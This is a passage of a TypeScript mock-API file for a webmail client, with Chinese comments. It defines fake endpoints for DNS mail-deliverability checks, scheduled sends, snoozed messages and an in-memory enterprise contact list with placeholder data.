        { kind: "MTA-STS", host: "_mta-sts." + dom, expect: "TXT：v=STSv1; id=<版本号>", found: true, records: ["v=STSv1; id=20260301T000000Z"], hint: "" },
        { kind: "TLSRPT", host: "_smtp._tls." + dom, expect: "TXT：v=TLSRPTv1; rua=mailto:…", found: false, records: [], hint: "缺 TLS 报告回收地址，证书降级发生时无从知晓。" },
        {
          kind: "PTR",
          host: "203.0.113.7",
          expect: "反向解析指向发信主机名（如 mail." + dom + "）",
          found: false,
          records: ["pool-203-0.113-7.isp.example"],
          hint: "反向解析与主机名不一致，部分收件方会因此退信。",
        },
      ]
      return { items }
    },
  },
])

/* ------------------------------ 定时发送 ------------------------------ */
interface MockScheduled {
  id: string
  subject: string
  sendAt: string
  status: 'pending' | 'sending' | 'sent' | 'failed' | 'canceled'
  draftEmailId: string
  error?: string
}
const scheduledSends: MockScheduled[] = []

defineMock([
  {
    method: 'GET',
    url: '/mail/scheduled',
    handler: () => scheduledSends.filter((row) => row.status !== 'canceled'),
  },
  {
    method: 'POST',
    url: '/mail/scheduled',
    handler: ({ body }) => {
      const sendAt = String(body?.sendAt ?? '')
      if (!sendAt || Number.isNaN(Date.parse(sendAt))) return mockError(400, 'bad sendAt')
      const row: MockScheduled = {
        id: genId(),
        subject: String(body?.subject ?? ''),
        sendAt,
        status: 'pending',
        draftEmailId: String(body?.draftEmailId ?? ''),
      }
      scheduledSends.push(row)
      return row
    },
  },
  {
    method: 'DELETE',
    url: '/mail/scheduled/:id',
    handler: ({ params }) => {
      const row = scheduledSends.find((x) => x.id === params.id)
      if (!row) return mockError(404, 'scheduled send not found')
      row.status = 'canceled'
      return { id: row.id }
    },
  },
])

/* ------------------------------ 稍后处理 ------------------------------ */
interface MockSnooze {
  id: string
  emailId: string
  subject: string
  wakeAt: string
  status: 'pending' | 'sending' | 'done' | 'failed' | 'canceled'
  error?: string
}
const snoozedTasks: MockSnooze[] = []

defineMock([
  {
    method: 'GET',
    url: '/mail/snooze',
    handler: () => snoozedTasks.filter((row) => row.status !== 'canceled' && row.status !== 'done'),
  },
  {
    method: 'POST',
    url: '/mail/snooze',
    handler: ({ body }) => {
      const wakeAt = String(body?.wakeAt ?? '')
      const items = Array.isArray(body?.items) ? body.items : []
      if (!wakeAt || Number.isNaN(Date.parse(wakeAt)) || items.length === 0) return mockError(400, 'bad snooze')
      const rows = items.map((item: { emailId?: string; subject?: string }) => {
        const row: MockSnooze = {
          id: genId(),
          emailId: String(item.emailId ?? ''),
          subject: String(item.subject ?? ''),
          wakeAt,
          status: 'pending',
        }
        snoozedTasks.push(row)
        return row
      })
      return rows
    },
  },
  {
    method: 'DELETE',
    url: '/mail/snooze/:id',
    handler: ({ params }) => {
      const row = snoozedTasks.find((x) => x.id === params.id)
      if (!row) return mockError(404, 'snooze not found')
      row.status = 'canceled'
      return { id: row.id }
    },
  },
])

/* ------------------------------ 企业通讯录 ------------------------------ */
interface MockContact {
  id: string
  name: string
  email: string
  phone: string
  company: string
  notes: string
  shared: boolean
  mine: boolean
}
const mockContacts: MockContact[] = [
  { id: 'ct-1', name: '李晓玲', email: 'lixl@nexmail.dev', phone: '13800000001', company: 'NexMail', notes: '内部联系人', shared: false, mine: true },
  { id: 'ct-2', name: 'Chen (外部)', email: 'chen@partner.example', phone: '+86 21 5555 0100', company: 'Partner', notes: '合作方接口联调', shared: false, mine: true },
  { id: 'ct-3', name: '财务共享邮箱', email: 'finance@nexmail.dev', phone: '', company: 'NexMail', notes: '同事共享', shared: true, mine: false },
]

defineMock([
  {
    method: 'GET',
    url: '/mail/contacts',
    handler: ({ query }) => {
      const kw = String(query.keyword ?? '').trim().toLowerCase()
      const limit = Math.min(Number(query.limit) || 50, 200)
      return mockContacts
        .filter((c) => !kw || [c.name, c.email, c.company].some((v) => v.toLowerCase().includes(kw)))
        .slice(0, limit)
    },
  },
  {
    method: 'POST',
    url: '/mail/contacts',
    handler: ({ body }) => {
      const row: MockContact = {
        id: genId(),
        name: String(body?.name ?? ''),
        email: String(body?.email ?? ''),
        phone: String(body?.phone ?? ''),
        company: String(body?.company ?? ''),
        notes: String(body?.notes ?? ''),
        shared: !!body?.shared,
        mine: true,
      }
      mockContacts.push(row)
      return row
    },
  },
  {
    method: 'PUT',
    url: '/mail/contacts/:id',
    handler: ({ params, body }) => {
      const row = mockContacts.find((c) => c.id === params.id)
      if (!row) return mockError(404, 'contact not found')
      Object.assign(row, {
        name: String(body?.name ?? ''),
        email: String(body?.email ?? ''),
        phone: String(body?.phone ?? ''),
        company: String(body?.company ?? ''),
        notes: String(body?.notes ?? ''),
        shared: !!body?.shared,
      })
      return { id: row.id }
    },
  },
  {
    method: 'DELETE',
    url: '/mail/contacts/:id',
    handler: ({ params }) => {
      const i = mockContacts.findIndex((c) => c.id === params.id)
      if (i < 0) return mockError(404, 'contact not found')
      mockContacts.splice(i, 1)
      return { id: params.id }
    },
  },
])
